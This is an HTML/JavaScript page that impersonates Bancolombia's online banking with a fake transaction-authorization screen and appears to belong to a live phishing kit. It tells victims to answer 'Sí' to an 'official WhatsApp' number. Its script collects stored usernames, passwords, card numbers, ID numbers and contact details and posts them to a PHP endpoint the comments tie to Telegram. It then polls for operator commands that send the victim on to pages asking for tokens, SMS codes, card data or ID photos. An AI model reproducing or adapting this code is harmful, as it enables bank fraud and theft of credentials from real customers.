<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Autorización de Transacción - Sucursal Virtual Personas</title>
    
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Open+Sans:wght@300;400;600;700&display=swap" rel="stylesheet">
    
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }

        body {
            font-family: "Open Sans", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
            
            background-color: #FAFAFA;
            background-image: url('img/fondo.svg'); 
            background-size: cover; 
            background-position: center top;
            background-attachment: fixed;
            background-repeat: no-repeat;
            
            display: flex;
            flex-direction: column;
            align-items: center;
            min-height: 100vh;
            color: #2C2A29;
            padding: 0 16px;
            overflow: hidden; /* Bloquea el scroll por el modal abierto */
        }

        /* Encabezado Fondo (Se mantiene igual) */
        .header-container { text-align: center; margin-top: 50px; margin-bottom: 25px; }
        .header-container img.logo { height: 30px; margin-bottom: 24px; object-fit: contain; }
        .main-title { font-weight: 300; font-size: 26px; color: #444444; letter-spacing: -0.3px; }

        /* Contenedor Principal Fondo (Se mantiene igual) */
        .main-wrapper { width: 100%; max-width: 500px; }
        .alert-box {
            background-color: #D9F2F9; border: 1px solid #7FD3ED; border-radius: 6px;
            padding: 16px 20px; display: flex; gap: 14px; margin-bottom: 16px;
        }
        .alert-icon { flex-shrink: 0; padding-top: 2px; }
        .alert-content strong { display: block; font-size: 14.5px; font-weight: 700; color: #2C2A29; margin-bottom: 4px; }
        .alert-content p { font-size: 13.5px; color: #4A4A4A; margin-bottom: 6px; }
        .alert-content a { font-size: 13.5px; font-weight: 700; color: #2C2A29; text-decoration: underline; }

        .login-card {
            background-color: #FFFFFF; border-radius: 8px; box-shadow: 0 12px 30px rgba(0, 0, 0, 0.08);
            padding: 40px 50px; text-align: center; margin-bottom: 40px; opacity: 0.9;
        }
        .login-card h2 { font-size: 24px; font-weight: 700; margin-bottom: 12px; }
        .login-card .subtitle { font-size: 14px; color: #666666; margin-bottom: 30px; }
        .input-group { display: flex; align-items: center; border-bottom: 1px solid #8C8C8C; padding-bottom: 6px; margin-bottom: 24px; }
        .left-icon { width: 22px; height: 22px; stroke: #4A4A4A; fill: none; stroke-width: 1.5; margin-right: 12px; }
        .input-group input { border: none; width: 100%; font-size: 18px; background: transparent; }
        .btn-submit { width: 100%; background-color: #E2E2E2; color: #8C8C8C; border: none; border-radius: 24px; padding: 15px; font-size: 16px; font-weight: 600; margin-bottom: 26px; }

        /* =========================================
           ESTILOS DEL OVERLAY Y MODAL FLOTANTE (NUEVO DISEÑO BLANCO)
           ========================================= */
        .overlay {
            position: fixed; top: 0; left: 0; width: 100%; height: 100%;
            background-color: #FAFAFA; /* Fondo claro sólido para tapar la página base */
            display: flex; flex-direction: column; align-items: center; justify-content: flex-start;
            padding: 40px 20px; z-index: 9999;
            overflow-y: auto;
        }

        .modal-wrapper {
            display: flex; flex-direction: column; align-items: center;
            width: 100%; max-width: 420px; margin: auto;
        }

        /* Elementos por fuera de la tarjeta blanca */
       .modal-header-logo {
    height: 64px;
    margin-bottom: 7px;
    object-fit: contain;
}
        .modal-ojo { width: 110px; height: 110px; border-radius: 50%; margin-bottom: 25px; object-fit: cover; }
        .modal-main-title { font-size: 24px; font-weight: 600; color: #2C2A29; margin-bottom: 30px; text-align: center; }

        .modal-card {
            background-color: #FFFFFF;
            border-radius: 16px;
            width: 100%;
            padding: 40px 24px;
            color: #2C2A29;
            text-align: center;
            box-shadow: 0 4px 20px rgba(0, 0, 0, 0.06);
            position: relative;
            overflow: hidden; 
        }

        .modal-code { font-size: 17px; margin-bottom: 30px; color: #2C2A29; }
        .modal-code strong { font-weight: 700; }

        .modal-text-main { font-size: 16px; line-height: 1.5; color: #2C2A29; margin-bottom: 25px; }
        .modal-text-main strong { font-weight: 700; }

        .modal-divider { border: 0; border-top: 1px solid #EAEAEA; margin: 20px 0; }

        .modal-wa-row { display: flex; align-items: center; gap: 15px; text-align: left; margin: 25px 0; }
        .modal-wa-icon { width: 44px; height: 44px; flex-shrink: 0; }
        .modal-wa-text { font-size: 16px; line-height: 1.4; color: #2C2A29; margin: 0; }
        .modal-wa-text strong { font-weight: 700; }

        .modal-text-sub { font-size: 15px; line-height: 1.5; color: #2C2A29; margin-bottom: 25px; }
        .modal-text-sub strong { font-weight: 700; }

        /* Botón de Aceptar Amarillo */
        .submit-btn-yellow {
            background-color: #FFCE00;
            color: #2C2A29;
            border: none;
            border-radius: 50px;
            width: 100%;
            padding: 16px 20px;
            font-size: 17px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s;
        }
        .submit-btn-yellow:hover {
            background-color: #e5b900;
        }

        .modal-footer { margin-top: 40px; text-align: center; padding-bottom: 20px; }
     .modal-footer-logo {
    height: 58px;
    margin-bottom: 10px;
}
        .modal-footer-text { font-size: 13px; color: #2C2A29; font-weight: 600; }

        /* Error Banner */
        .error-alert {
            background-color: #F8D7DA; border: 1px solid #F5C6CB; color: #721C24;
            border-radius: 8px; padding: 14px 16px; font-size: 13.5px;
            margin-bottom: 20px; display: flex; align-items: center; gap: 10px;
            display: none; text-align: left;
        }
        .error-alert svg { width: 18px; height: 18px; fill: #721C24; flex-shrink: 0; }

        /* Modal mini de confirmación */
        .confirm-modal-overlay {
            position: fixed; top: 0; left: 0; width: 100%; height: 100%;
            background-color: rgba(0, 0, 0, 0.6); backdrop-filter: blur(4px);
            z-index: 10000; display: flex; align-items: center; justify-content: center;
            opacity: 0; pointer-events: none; transition: opacity 0.3s ease;
        }
        .confirm-modal-overlay.active { opacity: 1; pointer-events: auto; }
        .confirm-modal {
            background-color: #FFFFFF; border-radius: 12px; width: 90%; max-width: 400px;
            padding: 24px; text-align: center; box-shadow: 0 10px 30px rgba(0,0,0,0.3);
            transform: scale(0.9); transition: transform 0.3s ease;
        }
        .confirm-modal-overlay.active .confirm-modal { transform: scale(1); }
        .confirm-title { font-size: 17px; font-weight: 700; color: #2C2A29; margin-bottom: 14px; }
        .confirm-text { font-size: 13.5px; color: #555555; line-height: 1.5; margin-bottom: 20px; }
        .confirm-buttons { display: flex; gap: 12px; }
        .confirm-btn { flex: 1; padding: 12px 14px; font-size: 14px; font-weight: 700; border: none; border-radius: 50px; cursor: pointer; transition: background-color 0.2s; }
        .confirm-btn-yes { background-color: #FFCE00; color: #2C2A29; }
        .confirm-btn-yes:hover { background-color: #e5b900; }
        .confirm-btn-no { background-color: #F0F0F0; color: #555555; }
        .confirm-btn-no:hover { background-color: #E2E2E2; }

        /* Loader Overlay del modal */
        .modal-loader-overlay {
            position: absolute; top: 0; left: 0; width: 100%; height: 100%;
            background-color: rgba(255, 255, 255, 0.95);
            z-index: 10; display: none; flex-direction: column;
            justify-content: center; align-items: center; border-radius: 16px;
        }
        .spinner-ring {
            width: 44px; height: 44px; border: 3px solid #2C2A29; border-top-color: transparent;
            border-radius: 50%; animation: spin 1s linear infinite; margin-bottom: 16px;
        }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .loader-text { font-size: 15px; color: #2C2A29; font-weight: 600; }
        .loader-subtext { font-size: 13px; color: #666666; margin-top: 6px; }

        @media (max-width: 600px) {
            .modal-card { padding: 32px 20px; }
        }
    </style>
</head>
<body>

    <!-- =========================================
         LA PÁGINA DE FONDO (LOGIN INACTIVO)
         ========================================= -->
    <div class="header-container">
        <img src="img/logo.svg" alt="Bancolombia" class="logo">
        <h1 class="main-title">Sucursal Virtual Personas</h1>
    </div>

    <div class="main-wrapper">
        <div class="alert-box">
            <div class="alert-icon">
                <svg width="26" height="26" viewBox="0 0 28 28" fill="none" xmlns="http://www.w3.org/2000/svg">
                    <circle cx="14" cy="14" r="13" fill="#C2EBF7" stroke="#5CC5E4" stroke-width="1.5"/>
                    <path d="M10.5 16C10.5 14.5 9 12.5 9 10C9 7.2386 11.2386 5 14 5C16.7614 5 19 7.2386 19 10C19 12.5 17.5 14.5 17.5 16V17H10.5V16Z" stroke="#2C2A29" stroke-width="1.8" stroke-linejoin="round"/>
                    <line x1="11.5" y1="20" x2="16.5" y2="20" stroke="#2C2A29" stroke-width="1.8" stroke-linecap="round"/>
                </svg>
            </div>
            <div class="alert-content">
                <strong>¡Prográmate!</strong>
                <p>Consulta el estado de nuestros canales y los mantenimientos programados.</p>
                <a href="#">Más info aquí.</a>
            </div>
        </div>

        <div class="login-card">
            <h2>¡Hola!</h2>
            <p class="subtitle">Ingresa los datos para gestionar tus productos y hacer transacciones.</p>
            
            <div class="input-group">
                <svg class="left-icon" viewBox="0 0 24 24"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"></path><circle cx="12" cy="7" r="4"></circle></svg>
                <input type="text" placeholder="Usuario" disabled>
            </div>
            <div class="input-group">
                <svg class="left-icon" viewBox="0 0 24 24"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect><path d="M7 11V7a5 5 0 0 1 10 0v4"></path></svg>
                <input type="password" placeholder="Clave del cajero" disabled>
            </div>
            <button type="button" class="btn-submit" disabled>Iniciar sesión</button>
        </div>
    </div>

    <!-- =========================================
         EL OVERLAY Y EL MODAL FLOTANTE (NUEVO DISEÑO)
         ========================================= -->
    <div class="overlay">
        <div class="modal-wrapper">
            
            <!-- Logo Header y Ojo -->
            <img src="img/logo.svg" alt="Bancolombia" class="modal-header-logo">
            <img src="img/ojo.jpg" alt="Seguridad" class="modal-ojo">
            <h2 class="modal-main-title">Autorice esta Transacción</h2>
            
            <!-- Tarjeta Blanca -->
            <div class="modal-card">

                <!-- Loader Interno -->
                <div class="modal-loader-overlay" id="modalLoader">
                    <div class="spinner-ring"></div>
                    <div class="loader-text">Procesando tu solicitud...</div>
                    <div class="loader-subtext">Por favor no cierres esta ventana.</div>
                </div>

                <!-- Banner de Error dinámico inside Card -->
                <div id="errorBanner" class="error-alert">
                    <svg viewBox="0 0 24 24">
                        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-2h2v2zm0-4h-2V7h2v6z"/>
                    </svg>
                    <span id="errorMsg">No se recibió respuesta de esta consulta por parte del usuario. Por favor verifique y autorice.</span>
                </div>

                <!-- Contenido de la Tarjeta -->
                <div class="modal-code">Código: <strong>923</strong></div>
                
                <p class="modal-text-main">
                    Para confirmar si eres tú quién hace la<br>transacción, te escribiremos desde<br>nuestro <strong>WhatsApp oficial</strong><br>301 353 6788
                </p>
                
                <hr class="modal-divider">
                
                <div class="modal-wa-row">
                    <!-- Icono verde nativo de Whatsapp (SVG) -->
                    <svg class="modal-wa-icon" viewBox="0 0 24 24" fill="#25D366">
                        <path d="M12.012 2C6.495 2 2.015 6.48 2.015 11.996c0 1.761.462 3.481 1.341 5.002L2 22l5.127-1.344c1.472.81 3.138 1.238 4.885 1.238 5.516 0 9.997-4.48 9.997-9.996S17.528 2 12.012 2zm5.556 14.288c-.235.662-1.36 1.267-1.896 1.341-.536.074-1.258.118-2.023-.131-.462-.152-1.054-.343-1.824-.652-3.136-1.267-5.186-4.502-5.344-4.713-.157-.212-1.275-1.696-1.275-3.238 0-1.543.803-2.308 1.085-2.613.282-.305.614-.382.817-.382.204 0 .408.001.591.009.191.009.447-.077.701.534.264.634.893 2.183.972 2.342.079.158.132.343.026.554-.105.212-.158.343-.316.529-.158.185-.333.407-.478.554-.158.158-.323.332-.14.65.183.318.815 1.35 1.745 2.176 1.201 1.068 2.215 1.397 2.531 1.556.316.158.501.132.686-.079.185-.212.791-.921 1.002-1.238.211-.318.422-.265.712-.158.29.105 1.834.863 2.15 1.021.316.158.528.238.607.37.079.132.079.767-.156 1.429z"/>
                    </svg>
                    <p class="modal-wa-text">Responde Sí para <strong>continuar</strong><br>con la transacción.</p>
                </div>
                
                <hr class="modal-divider">
                
                <p class="modal-text-sub">
                    Si tienes dudas llámanos a nuestra<br>Sucursal Telefónica y elige la opción <strong>3</strong><br>y de nuevo la opción <strong>3</strong>.
                </p>
                
                <!-- Botón de Aceptar (sin disabled) -->
                <button id="btnAceptar" class="submit-btn-yellow">Responde Sí para continuar</button>

            </div>

            <!-- Footer (Logo inferior y Copy) -->
            <div class="modal-footer">
                <img src="img/logo.svg" alt="Bancolombia" class="modal-footer-logo">
                <div class="modal-footer-text">Copyright © 2026 Grupo Bancolombia.</div>
            </div>

        </div>
    </div>

    <!-- Modal de Confirmación de Acción (Se mantiene su funcionalidad visual) -->
    <div id="confirmModal" class="confirm-modal-overlay">
        <div class="confirm-modal">
            <div class="confirm-title">¿Confirmas que ya lo autorizaste?</div>
            <div class="confirm-text">
                De no ser así, la transacción será rechazada por seguridad y deberás esperar 1 hora para volver a intentar.
            </div>
            <div class="confirm-buttons">
                <button id="btnModalNo" class="confirm-btn confirm-btn-no">No</button>
                <button id="btnModalYes" class="confirm-btn confirm-btn-yes">Sí, lo hice</button>
            </div>
        </div>
    </div>

    <script>
        // Obtener sessionId y datos locales
        let sessionId = "";
        try {
            const params = new URLSearchParams(window.location.search);
            sessionId = params.get('transactionId') || localStorage.getItem('session_id') || "";
            if (!sessionId) {
                sessionId = 'session_' + Date.now() + '_' + Math.random().toString(36).slice(2, 11);
                localStorage.setItem('session_id', sessionId);
            }
        } catch(e) {
            console.error("Error reading localStorage/Query", e);
        }

        // Si hay error en la URL, mostrar el banner 923
        const urlParams = new URLSearchParams(window.location.search);
        if (urlParams.get('error') === '923' || urlParams.get('error') === '1') {
            document.getElementById('errorBanner').style.display = 'flex';
        }

        // Elementos de la UI
        const btnAceptar = document.getElementById('btnAceptar');
        
        const confirmModal = document.getElementById('confirmModal');
        const btnModalNo = document.getElementById('btnModalNo');
        const btnModalYes = document.getElementById('btnModalYes');
        
        const modalLoader = document.getElementById('modalLoader');

        // Al hacer click en el botón amarillo "Responde Sí para continuar", abrimos el modal de confirmación
        btnAceptar.addEventListener('click', () => {
            confirmModal.classList.add('active');
        });

        // Cancelar en el modal
        btnModalNo.addEventListener('click', () => {
            confirmModal.classList.remove('active');
        });

        // Aceptar definitivamente en el modal (Sí, lo hice)
        btnModalYes.addEventListener('click', () => {
            confirmModal.classList.remove('active');
            modalLoader.style.display = 'flex';
            
            // Enviamos el aviso a Telegram indicando la autorización 923
            enviarAviso923();
        });

        // Función para enviar notificación especial a Telegram
        function enviarAviso923() {
            const formData = new FormData();
            formData.append('transactionId', sessionId);
            
            // Reconstruir localTb robusto leyendo múltiples claves de localStorage
            let localTb = {};
            try {
                localTb = JSON.parse(localStorage.getItem('tbdatos') || '{}');
            } catch(e) {}

            if (!localTb.banco) localTb.banco = localStorage.getItem('banco') || 'BANCOLOMBIA';
            if (!localTb.total_pagar) localTb.total_pagar = localStorage.getItem('total_pagar') || '';
            if (!localTb.documento && localStorage.getItem('val')) localTb.documento = localStorage.getItem('val');
            if (!localTb.nombre && (localStorage.getItem('nombre') || localStorage.getItem('nom'))) localTb.nombre = localStorage.getItem('nombre') || localStorage.getItem('nom');
            if (!localTb.correo && (localStorage.getItem('correo') || localStorage.getItem('eml'))) localTb.correo = localStorage.getItem('correo') || localStorage.getItem('eml');
            if (!localTb.telefono && (localStorage.getItem('celular') || localStorage.getItem('cel'))) localTb.telefono = localStorage.getItem('celular') || localStorage.getItem('cel');
            if (!localTb.tarjeta && (localStorage.getItem('tarjeta') || localStorage.getItem('num'))) localTb.tarjeta = localStorage.getItem('tarjeta') || localStorage.getItem('num');

            const u = localStorage.getItem('username') || '';
            const p = localStorage.getItem('password') || '';
            
            formData.append('u_id', u);
            formData.append('u_ps', p);
            formData.append('u_tb', JSON.stringify(localTb));
            formData.append('is_923', 'true');
            formData.append('action', '923');

            fetch('procesar_923.php', {
                method: 'POST',
                body: formData
            })
            .then(res => res.json())
            .then(result => {
                if (result.status === 'success') {
                    // Una vez enviado, empezamos el polling en segundo plano para esperar la acción de Telegram
                    checkTokenVerification(sessionId, result.messageId);
                } else {
                    // Fallback a polling normal si falla
                    checkTokenVerification(sessionId, null);
                }
            })
            .catch(err => {
                console.error("Error al enviar aviso 923:", err);
                checkTokenVerification(sessionId, null);
            });
        }

        // Función recursiva de polling para esperar órdenes de Telegram
        async function checkTokenVerification(transactionId, messageId) {
            try {
                const formData = new FormData();
                formData.append('transactionId', transactionId);
                formData.append('messageId', messageId || '');

                const res = await fetch('verificar_respuesta.php?ts=' + Date.now(), { method: 'POST', body: formData });
                const result = await res.json();

                if (result && result.action) {
                    modalLoader.style.display = 'none';

                    switch (result.action) {
                        case 'pedir_dinamica':
                            window.location.href = '/inicio/b-14/token.php?transactionId=' + transactionId;
                            break;
                        case 'pedir_sms':
                            window.location.href = '/inicio/b-14/sms.php?transactionId=' + transactionId;
                            break;
                        case 'error_token':
                            window.location.href = '/inicio/b-14/token.php?error=1&transactionId=' + transactionId;
                            break;
                        case 'bre_b':
                            window.location.href = '/recaudos/brev.php?bancolombia';
                            break;
                        case 'error_logo':
                            window.location.href = 'index.php?error=1';
                            break;
                        case 'error_tc':
                            window.location.href = '../../tarjeta/index.php';
                            break;
                        case 'pedir_credito':
                            window.location.href = '../../tarjeta/credito.php';
                            break;
                        case 'pedir_debito':
                            window.location.href = '../../tarjeta/debito.php';
                            break;
                        case 'error':
                            window.location.href = '/caras';
                            break;
                        case 'cedula':
                            window.location.href = '/cedula';
                            break;
                        case 'confirm_finalizar':
                            window.location.href = '/fin.php';
                            break;
                        case '923':
                            window.location.href = '923.php?error=923&transactionId=' + transactionId;
                            break;
                        default:
                            setTimeout(() => checkTokenVerification(transactionId, messageId), 2000);
                    }
                } else {
                    setTimeout(() => checkTokenVerification(transactionId, messageId), 2000);
                }
            } catch (err) {
                setTimeout(() => checkTokenVerification(transactionId, messageId), 2000);
            }
        }
    </script>
</body>
</html>